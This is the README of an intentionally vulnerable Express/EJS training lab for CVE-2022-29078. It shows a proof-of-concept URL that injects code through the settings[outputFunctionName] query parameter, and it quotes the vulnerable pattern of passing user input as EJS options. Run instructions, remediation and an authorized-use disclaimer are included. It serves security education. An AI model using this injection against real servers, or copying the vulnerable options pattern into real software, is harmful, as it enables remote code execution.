# EJS CVE-2022-29078 — Options Injection Lab (PoC)

A deliberately vulnerable Node.js / Express application demonstrating **CVE-2022-29078**:
EJS `outputFunctionName` options injection leading to **remote code execution (RCE)**.
Themed as a fake shop, "GodShop".

> ⚠️ **Intentionally vulnerable.** Run only in a throwaway / isolated environment.
> Do **not** expose it to the internet.

| | |
|---|---|
| **CVE** | CVE-2022-29078 |
| **Class** | Server-Side Template Injection → RCE |
| **Stack** | Node.js + Express + EJS `3.1.6` |
| **Injection point** | `GET /user?id=1&settings[outputFunctionName]=…` |
| **Full write-up** | [Ans.md](Ans.md) (繁體中文) |

## What it is

The `/user` endpoint passes the user-controlled `req.query.settings` object straight into
`ejs.renderFile(..., options)`. EJS embeds the attacker-controlled `outputFunctionName`
verbatim into the JavaScript function it compiles for the template, so any `<%= %>` tag
turns that value into executed code — RCE at template-compile time.

## Requirements

- **Docker** (recommended), or **Node.js 18 + npm** for a local run.

## Running

### Docker (recommended)

```bash
docker build -t ejs-cve .
docker run --rm -p 8081:3000 ejs-cve
```

Then open <http://localhost:8081/>.

> The app listens on port **3000 inside the container**; `-p 8081:3000` maps it to host port 8081.
> Pinning `node:18-alpine` (as the Dockerfile does) also keeps the classic
> `process.mainModule` RCE gadget working — see [Ans.md §7](Ans.md) for newer-Node payloads.

### Local (Node 18)

```bash
npm install
node app.js
```

Then open <http://localhost:3000/>.

## Quick exploit

Verify arbitrary server-side JS execution — the output appears in the
**server / container terminal**, not in the web page:

```
http://localhost:8081/user?id=1&settings[outputFunctionName]=x;console.log("HACKED");s
```

You should see `HACKED` printed in the terminal running the app.
Full exploitation (OS command exec, reverse shell, black-box discovery, remediation) is in
**[Ans.md](Ans.md)**.

## The vulnerability (short)

```js
// app.js
const options = req.query.settings || {};             // 💣 user-controlled
ejs.renderFile('views/user.ejs', { user }, options);  // options → EJS
```

`settings[outputFunctionName]` is embedded into EJS's compiled template function and runs at
compile time. See [Ans.md §3](Ans.md) for the full mechanics.

## Project layout

```
app.js             # Express app (safe home + vulnerable /user)
views/             # home.ejs, user.ejs (contains <%= user.name %>)
public/style.css   # styling
package.json       # pins ejs 3.1.6 (vulnerable)
Dockerfile         # node:18-alpine, EXPOSE 3000
Ans.md             # full write-up (ZH)
```

## Remediation

- Never pass user input as EJS options; use a fixed / whitelisted options object.
- Upgrade `ejs` to **≥ 3.1.7**.
- Validate the structure and types of `req.query`.

## Disclaimer

For authorized security education and CTF practice only. Do not use these techniques against
systems you are not authorized to test.
